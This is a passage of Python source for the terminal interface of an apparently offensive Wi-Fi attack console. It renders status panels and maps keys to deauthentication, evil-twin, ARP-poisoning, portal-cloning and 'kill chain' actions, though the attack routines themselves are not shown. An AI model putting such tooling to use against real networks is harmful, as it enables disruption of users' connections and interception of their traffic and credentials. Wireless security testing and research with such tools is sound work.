                f"   {FG_CYAN}│{RESET} {FG_SLATE}INJECTION VEC:{RESET} {FG_WHITE}{'RAW 802.11 Socket':<17}{RESET} {FG_CYAN}│{RESET} {FG_SLATE}DRIVER:{RESET} {FG_ICE}{'mac80211/nl80211':<18}{RESET} {FG_CYAN}│{RESET} {FG_SLATE}TX POW:{RESET} {FG_AMBER}{'+20 dBm (100mW)':<16}{RESET} {FG_CYAN}│{RESET}",
                f"   {FG_CYAN}│{RESET} {FG_SLATE}CAPTIVE FLOW :{RESET} {FG_WHITE}{'Dynamic Adaptive':<17}{RESET} {FG_CYAN}│{RESET} {FG_SLATE}DNS   :{RESET} {FG_ICE}{'Wildcard Spoof (*)':<18}{RESET} {FG_CYAN}│{RESET} {FG_SLATE}STATUS:{RESET} {st_col}{status_val:<16}{RESET} {FG_CYAN}│{RESET}",
                f"   {FG_CYAN}└{'─' * 90}┘{RESET}",
            ]
            for dl in deck_lines[:space_left]:
                lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(dl, inner_w)}{FG_CRIMSON}║\033[K{RESET}")

        # If zero events and spare line, show clean idle status
        if len(self.events) == 0 and len(lines) < rows - 3:
            idle_msg = f"   {FG_MUTED}[•] Promiscuous 802.11 sniffer listening on {mon}... (select target with [SPACE/ENTER], press [1/S] recon, [2] deauth){RESET}"
            lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(idle_msg, inner_w)}{FG_CRIMSON}║\033[K{RESET}")

        # Clean empty padding so the box borders stay perfectly rectangular without duplicate text
        while len(lines) < rows - 3:
            lines.append(f"{FG_CRIMSON}║{RESET}{' ' * inner_w}{FG_CRIMSON}║\033[K{RESET}")

        # ---------------- 5. COMBAT ACTION BAR ----------------
        lines.append(f"{FG_CRIMSON}╠{'═' * inner_w}╣{RESET}")
        act_bar = f" {FG_WHITE}{BOLD}[ENTER/SPACE]{RESET} Lock Target │ {FG_WHITE}{BOLD}[TAB/↑↓]{RESET} Move │ {FG_WHITE}{BOLD}[1/S]{RESET} Scan │ {FG_WHITE}{BOLD}[2]{RESET} Deauth │ {FG_WHITE}{BOLD}[3]{RESET} EvilTwin │ {FG_WHITE}{BOLD}[A]{RESET} ArpPoison │ {FG_WHITE}{BOLD}[C]{RESET} Clone │ {FG_WHITE}{BOLD}[K]{RESET} KillChain │ {FG_WHITE}{BOLD}[X/Q]{RESET} Disarm/Exit"
        lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(act_bar, inner_w)}{FG_CRIMSON}║\033[K{RESET}")
        lines.append(f"{FG_CRIMSON}╚{'═' * inner_w}╝\033[K{RESET}")

        # Render to Alternate Screen buffer
        output = "\033[H" + "\n".join(lines[:rows])
        sys.stdout.write(output)
        sys.stdout.flush()

    def run(self):
        # Configure terminal: Alternate Screen Buffer + Hide Cursor
        sys.stdout.write("\033[?1049h\033[?25l\033[2J\033[H")
        sys.stdout.flush()

        if IS_POSIX:
            try:
                fd = sys.stdin.fileno()
                self.old_termios = termios.tcgetattr(fd)
                tty.setcbreak(fd)
            except Exception:
                pass

        try:
            while self.running:
                self.poll_telemetry()
                self.render()

                key = self._get_key()
                if key:
                    self._handle_key(key)

                time.sleep(0.18)
        finally:
            self._cleanup()

    def _get_key(self) -> Optional[str]:
        if not IS_POSIX:
            try:
                import msvcrt
                if msvcrt.kbhit():
                    ch = msvcrt.getch()
                    if ch in (b"\x00", b"\xe0"):
                        ch2 = msvcrt.getch()
                        if ch2 == b"H": return "UP"
                        if ch2 == b"P": return "DOWN"
                        if ch2 == b"K": return "LEFT"
                        if ch2 == b"M": return "RIGHT"
                    if ch in (b"\r", b"\n"): return "ENTER"
                    if ch == b"\t": return "TAB"
                    if ch == b" ": return "SPACE"
                    return ch.decode("utf-8", errors="ignore")
            except Exception:
                pass
            return None
        try:
            rlist, _, _ = select.select([sys.stdin], [], [], 0.02)
            if rlist:
                ch = sys.stdin.read(1)
                if ch == "\033":
                    # Fully consume multi-byte escape sequence to prevent leaking trailing letters (e.g. 'C' or 'A')
                    seq = ""
                    while True:
                        r2, _, _ = select.select([sys.stdin], [], [], 0.05)
                        if not r2:
                            break
                        next_ch = sys.stdin.read(1)
                        seq += next_ch
                        if len(seq) >= 2 and (next_ch.isalpha() or next_ch in ("~", "H", "F")):
                            break

                    if seq in ("[A", "OA"):
                        return "UP"
                    elif seq in ("[B", "OB"):
                        return "DOWN"
                    elif seq in ("[C", "OC"):
                        return "RIGHT"
                    elif seq in ("[D", "OD"):
                        return "LEFT"
                    elif seq in ("[5~", "[I"):
                        return "PAGE_UP"
                    elif seq in ("[6~", "[G"):
                        return "PAGE_DOWN"
                    elif seq in ("[Z",):
                        return "SHIFT_TAB"
                    elif seq == "":
                        return "ESC"
                    # Discard any unhandled terminal escapes so they NEVER trigger action keys
                    return None

                if ch in ("\r", "\n"):
                    return "ENTER"
                if ch == "\t":
                    return "TAB"
                if ch == " ":
                    return "SPACE"
                return ch
        except Exception:
            pass
        return None

    def _handle_key(self, k: str):
        aps = list(self.ap_map.values())
        if k in ("UP", "LEFT", "PAGE_UP", "SHIFT_TAB"):
            if aps:
                if k == "PAGE_UP":
                    self.cursor_idx = max(0, self.cursor_idx - 5)
                else:
                    self.cursor_idx = (self.cursor_idx - 1) % len(aps)
        elif k in ("DOWN", "RIGHT", "TAB", "PAGE_DOWN"):
            if aps:
                if k == "PAGE_DOWN":
                    self.cursor_idx = min(len(aps) - 1, self.cursor_idx + 5)
                else:
                    self.cursor_idx = (self.cursor_idx + 1) % len(aps)
        elif k in ("ENTER", "SPACE"):
            self.lock_target()
        elif k in ("1", "m", "M", "s", "S"):
            self.toggle_stage1_recon()
        elif k in ("2", "d", "D"):
            self.toggle_stage2_deauth()
        elif k in ("3", "e", "E"):
            self.toggle_stage3_eviltwin()
        elif k in ("k", "K"):
            self.toggle_kill_chain()
        elif k in ("a", "A"):
            self.toggle_arp_poison()
        elif k in ("c", "C"):
            self.clone_portal()
        elif k in ("x", "X"):
            self.disarm_all()
        elif k in ("q", "Q", "\x03", "ESC"):
            self.disarm_all()
            self.running = False

    def _cleanup(self):
        if IS_POSIX and self.old_termios:
            try:
                fd = sys.stdin.fileno()
                termios.tcsetattr(fd, termios.TCSADRAIN, self.old_termios)
            except Exception:
                pass
        sys.stdout.write("\033[?1049l\033[?25h\033[0m\n")
        sys.stdout.flush()


def main():
    broker = "http://127.0.0.1:8080"
    if len(sys.argv) > 1:
        broker = sys.argv[1]
    console = CovertConsole(broker)
    console.run()


if __name__ == "__main__":
    main()
